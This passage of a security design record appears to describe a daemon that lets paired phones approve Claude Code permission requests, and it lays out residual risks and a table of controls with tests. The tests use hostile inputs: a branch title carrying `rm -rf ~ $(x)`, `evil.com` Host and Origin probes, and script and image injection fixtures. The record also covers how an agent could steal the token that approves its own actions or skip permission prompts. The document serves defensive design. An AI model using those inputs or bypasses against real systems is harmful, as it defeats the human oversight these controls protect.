- Minimize dependencies in the daemon, hooks and MCP: prefer Bun built-ins (`Bun.serve`, `bun:sqlite`, `crypto`). A new runtime dependency in these packages needs a one-line justification in the PR description.
- GitHub Actions: pin by commit SHA, default to `permissions: contents: read`, give PR builds no secrets, and never use `pull_request_target`.
- CI gates: typecheck, tests, lint, codegen up to date (SPEC §10), `gitleaks`, the fixture linter, and `osv-scanner` on the lockfiles (weekly + every PR).
- Renovate or Dependabot PRs are reviewed like any other PR. No automerge.
- No Tauri auto-updater in v1 (local builds). The launchd plist is in `~/Library/LaunchAgents`, mode 0644, and points to an absolute daemon path that other users cannot write.

**App updates (2026-12).** The Mac app asks `api.github.com` for the latest release every six hours (a setting turns this
off) and installs one only on a click. It accepts only files of this repository over HTTPS, with the SHA-256 that GitHub
lists, the app's bundle id and the announced version. The build has no Developer ID, so nothing proves who made it beyond
GitHub's word: whoever can publish a release there can offer an update. That is why it is never installed by itself.

## 5. Consequences

- **Good (if H1/H2 are accepted):** a stolen local token is worthless off the Mac and cannot approve anything. A stolen phone token is worthless from any other node. Every approval can be traced to a device. MCP fan-out is bounded.
- **Cost:** pairing needs a confirmation on the Mac. The remote listener depends on the `tailscale` CLI being reachable (or needs an explicit opt-out). The desktop app cannot approve permissions in v1 (it doesn't need to: the TUI is right there).
- **Residual risks:**
  - **R1:** same-uid code with unsupervised shell. Mitigation **[H6]**: opt-in `ccx install --harden` adds best-effort `permissions.deny` rules `Read($CCX_HOME/**)` and `Edit($CCX_HOME/**)` (they do not stop `Bash(cat …)`), and recommends an `ask` rule for `Bash(tmux send-keys:*)`. Not installed by default until H6 is answered.
  - **R2:** we trust the Tailscale coordination server and Apple.
  - **R3:** someone with the phone unlocked can approve permissions.
  - **R4:** squatting the loopback TCP port while the daemon is down, until the Unix socket lands (D14).
  - **R5:** in serve mode, local processes can reach L-serve directly and forge forwarded identity headers (D4). Tokens and the Mac-side pairing confirmation still gate access.

## 6. Alternatives considered (rejected by this proposal)

- **One shared token everywhere** (SPEC §4.7 as written; the baseline until H1 is answered): no per-device revocation, and the agent could read the token that approves things.
- **mTLS / custom CA:** heavy certificate management on iOS. WireGuard already authenticates the nodes.
- **Tailscale identity only, no token:** local processes and shared nodes would get in. Rejected as the *sole* control, but kept as a second factor (D7, D11).
- **Embedding `tsnet` so the daemon is its own tailnet node:** would isolate the daemon nicely, but it is Go and the daemon is Bun. Revisit later.
- **Binding `0.0.0.0` with a firewall:** violates SPEC §0.9.

## 7. Open questions (verify in M0 / M5)

Technical unknowns only; policy questions for the human are H1–H7 in §1a.

1. Exact `PermissionRequest` hook name, payload, decision output format, and what happens to a running hook when the user answers in the TUI (ADR 0001). Affects the "cancelled" handling in D15.
2. Does `--fork-session` carry session-scoped "allow for this session" grants into the fork? If yes, D17 must say how MCP-spawned forks avoid inheriting them.
3. Does a bracketed paste that starts with `!` switch the TUI into bash mode? D17 rejects such MCP prompts either way. This answer decides whether device prompts need a warning.
4. Does iOS ATS (`NSAllowsLocalNetworking`) allow plain `http://100.x`? If not, serve mode (D4) becomes the default on iOS.

## 8. Implementation checklist

Owner milestone in brackets. "Test" names the test that must exist and pass in CI (paths are suggestions). Daemon tests run
with a temp `CCX_HOME` and a **fake `tailscale` binary** (`CCX_TAILSCALE_BIN`) that prints scripted `ip -4`, `whois --json` and
`serve status --json` output. Tests never touch the real `~/.ccx`, `~/.claude*`, or launchd.
Rows tagged [H<n>] test the proposal; until the human answers, implement and test the §1a baseline instead.

| # | Control | Where enforced | Test that proves it |
|---|---|---|---|
| C1 [M2] | Binds only 127.0.0.1 + Tailscale IPv4; config with `0.0.0.0`, `::`, `localhost`, or a LAN IP refuses to start | `daemon/src/net/listeners.ts`, config validation | `listeners.test.ts`: fake TS IP → bound addrs == {127.0.0.1, 100.64.0.5}; each forbidden host → startup throws |
| C2 [M2] | TS IP comes only from the tailscale CLI, must be in 100.64/10 and on a `utun` interface | `net/tailscale.ts` | fake CLI returns `192.168.1.5` or 100.x not on utun → no remote listener |
| C3 [M2] | Late Tailscale / IP change → rebind; TS down → loopback only | `net/listeners.ts` poller | fake CLI: none → 100.64.0.5 → 100.64.0.9 → none; check bound addrs at each step, old addr connection closed |
| C4 [M2] | Funnel on 47800/47801 → no remote listener | `net/tailscale.ts` | fake `serve status` with AllowFunnel → remote down, alert emitted |
| C5 [M2] | Endpoint ↔ listener class matrix (hooks, statusline, PTY, pairing start, admin = local only; pair/claim = remote only) | `http/router.ts` route table | table-driven test over every route × listener → 404 where disallowed |
| C6 [M2] | Host and Origin allowlists (DNS rebinding, CSWSH) | `http/middleware/host.ts` | `Host: evil.com` → 421; WS upgrade with `Origin: https://evil.com` → 403 |
| C7 [M2] | Token is 256-bit CSPRNG, `ccx_` prefix, atomic 0600 write; `$CCX_HOME` 0700 | `auth/token.ts` | stat modes; length/charset; concurrent writes leave exactly one valid file |
| C8 [M2] | Refuse to start on loose perms or foreign owner | `auth/token.ts` startup check | chmod 0644 → startup error with fix hint; file unchanged |
| C9 [M2] | Constant-time hashed compare; device lookup by id | `auth/verify.ts` | unit test; lint rule or grep test: no `===` on token values |
| C10 [M2] [H1, H2] | Credential scope matrix (D9): local on L-local only; device on remote only; local token cannot decide permissions | `auth/scopes.ts` | table-driven: credential × listener × route → expected status (incl. local → `POST /v1/permissions/:id` = 403) |
| C11 [M2] | No tokens in URLs | `http/middleware/no-query-secrets.ts` | `?token=x` → 400 |
| C12 [M2] | WS auth before upgrade; subprotocol fallback only on L-local; server echoes only `ccx.v1` | `ws/upgrade.ts` | no auth → 401 and no socket; fallback on remote → 401; response protocol header == `ccx.v1` |
| C13 [M2] | Rotate/revoke closes affected sockets with 4401 | `auth/sessions.ts` | open WS, rotate → close code 4401; new token works, old → 401 |
| C14 [M2] | Remote auth-failure rate limit; none on loopback | `http/middleware/ratelimit.ts` | 11 bad attempts from a remote IP → 429; 100 bad attempts on loopback → still 401 |
| C15 [M2] | Remote whois login allowlist + node binding; fail closed | `net/whois.ts` | fake whois with other login → 403; whois error → 503; empty allowlist → only open-window pair/claim reachable; device token from a different node → 401 [H1] |
| C16 [M2] | Canary: token never in logs, audit, stderr, argv | logger redactor; hook scripts | run whole suite with a known canary token, grep all captured logs and audit → 0 hits; hook test with a `curl` shim records argv/env → no token |
| C17 [M2] | Hook ingest: event allowlist (shared from `packages/protocol`), 2 MiB cap, session↔thread binding | `routes/hooks.ts` | every event `packages/hooks` installs → 2xx; unknown event → 404; 3 MiB → 413; session bound to T1 posting as T2 → rejected + audited |
| C18 [M2] | Hooks fail open (exit 0, no output) when the daemon is down, slow, or returns 401 | `packages/hooks` | run hook with closed port / 5s-sleep server / 401 / missing token / malformed stdin → exit 0 within 1s (500 ms budget + process start), empty stdout |
| C19 [M2] | EADDRINUSE → daemon exits non-zero | `net/listeners.ts` | occupy port first → exit code ≠ 0, message names the port |
| C20 [M2] | Exports are git-ignored via `info/exclude`, with fallback to `$CCX_HOME` | `exports/writer.ts` | temp repo without ignore → exclude added, `git status --porcelain` clean; read-only exclude → fallback path |
| C21 [M2] | argv-only spawning; branch/path sanitizing | `tmux/*.ts`, `git/*.ts` | title `"; rm -rf ~ $(x)` → branch `ccx/rm-rf-x`; worktree path stays under root; grep test: no `shell: true` / `sh -c` |
| C22 [M2] | Control/bidi stripping; literal send-keys | `threads/prompt.ts` | prompt containing `\x1b[2J` and U+202E → stripped; tmux shim sees `-l` or a paste-buffer |
| C23 [M2] [H1] | Pairing: 128-bit single-use code, 120s TTL, 5 failures close the window, source ≠ own node, Mac-side confirm | `pairing/*.ts`, CLI `ccx pair` | expired → 410; reuse → 404; 6th bad try → closed; claim from own node/loopback → 403; unconfirmed → no token issued |
| C24 [M2] | `ccx token rotate` / `ccx devices revoke` | CLI + `routes/admin.ts` | revoke → device token 401, push token deleted, audit line |
| C25 [M3] [H4] | MCP caps: live threads, children per parent, depth, rate limits | `threads/service.ts` (global), `routes/mcp.ts` | 21st thread → error; 5th child → error; depth 4 → error; 2 spawns within 20s → second denied; each denial audited |
| C26 [M3] [H3] | MCP project scoping; never raw paths; no project creation | `routes/mcp.ts` | cross-project without `allowMcpSpawnFrom` → error; path-like project → error |
| C27 [M3] [H5] | MCP prompt rules: ≤8 KiB, reject leading `!` `/` `#`, logged in full | `routes/mcp.ts` | each prefix → error; accepted prompt appears in audit |
| C28 [M3] | Spawned threads launched without bypass flags, unless the user turned them on for this Mac; `--allow-dangerously-skip-permissions` (only a choice for the user's ⇧Tab) once they accepted Claude Code's warning (`PUT /v1/settings/claude`: loopback and main token only, never a paired device or an MCP client); trust dialogs never auto-accepted | `tmux/launch.ts` | snapshot the launch argv: no `--dangerously-skip-permissions`, `--permission-mode`, `--allowedTools`; no write to `~/.claude.json` (temp HOME check) |
| C29 [M4] | Tauri CSP (no daemon origin in `connect-src`), no raw HTML, no remote images, minimal capabilities; token not in webview | `apps/desktop/src-tauri/tauri.conf.json`, renderer | Playwright: transcript fixture with `<img src=http://…>` and `<script>` → no network request, no script; grep webview bundle/storage for `ccx_` → none |
| C30 [M5] | iOS Keychain attrs (`AfterFirstUnlockThisDeviceOnly`, not synchronizable, shared access group) | `apps/ios/…/TokenStore.swift` | XCTest reads back the item attributes |
| C31 [M5] | iOS markdown renderer: no HTML/JS, no remote image auto-load | `ChatView` renderer | snapshot test with a malicious fixture; URLProtocol stub records 0 image fetches |
| C32 [M5] | SSH: key-only, host-key pin from QR, hard fail on mismatch | `apps/ios/…/SSH/*` | test against a local sshd fixture with a wrong host key → connection refused, no prompt |
| C33 [M6] [H2] | Permission decision: device-only, threadId + digest match, one-shot CAS, 120s expiry, cancelled when the hook connection closes | `routes/permissions.ts`, `permissions/store.ts` | wrong thread/digest → 409; double allow (parallel) → exactly one 200 then 409; after expiry → 410; hook aborts → 410 |
| C34 [M6] | Fail safe: errors/timeouts → no decision → TUI prompt; ccx writes no persistent allow rules | `packages/hooks/permission`, daemon | kill daemon mid-wait → hook prints no decision, exit 0; settings file in temp HOME unchanged after 100 approvals |
| C35 [M6] | Audit entries for request, decision, expiry, cancellation | `audit/log.ts` | e2e: request → allow → 3 lines with matching permissionId; file mode 0600 |
| C36 [M6] [H7] | Push payload carries only IDs; Allow shown only after a successful daemon fetch; actions require authentication | `packages/push` payload builders, iOS NSE | payload snapshot has no tool/command text; NSE test with fetch failure → category without Allow; action options include `.authenticationRequired` |
| C37 [M6] | APNs key 0600, JWT never logged | `packages/push` config loader / sender | perm check on load; canary (C16) covers the JWT |
| C38 [CI] | Lockfiles frozen, actions pinned by SHA, gitleaks, fixture linter, osv-scanner | `.github/workflows/*` | the workflow itself; a PR that adds an unpinned action or a fixture containing `/Users/realname` must fail |

## 9. API surface this ADR assumes

New or changed routes on top of SPEC §4.7, for `apps/daemon` / `packages/protocol` to adopt or reject in review
(device routes and device-only scopes depend on H1/H2):
`POST /v1/pairing` (local), `POST /v1/pair/claim` (remote, code-gated), `GET /v1/devices`, `DELETE /v1/devices/:id` (local),
`DELETE /v1/devices/self` (device), `POST /v1/admin/rotate-token` (local), `POST /v1/push/register` (device), `/v1/mcp/*` (local),
`POST /v1/permissions/:id` body `{ threadId, inputDigest, decision }`, and error statuses `401/403/404/409/410/413/421/429/503` as used above.
Headers: `Authorization: Bearer`, `X-Ccx-Thread-Id` (hooks/statusline).
Files: `$CCX_HOME/token`, `$CCX_HOME/audit.jsonl`, `$CCX_HOME/apns.json`, `$CCX_HOME/apns/`, `$CCX_HOME/run/daemon.sock` (later).
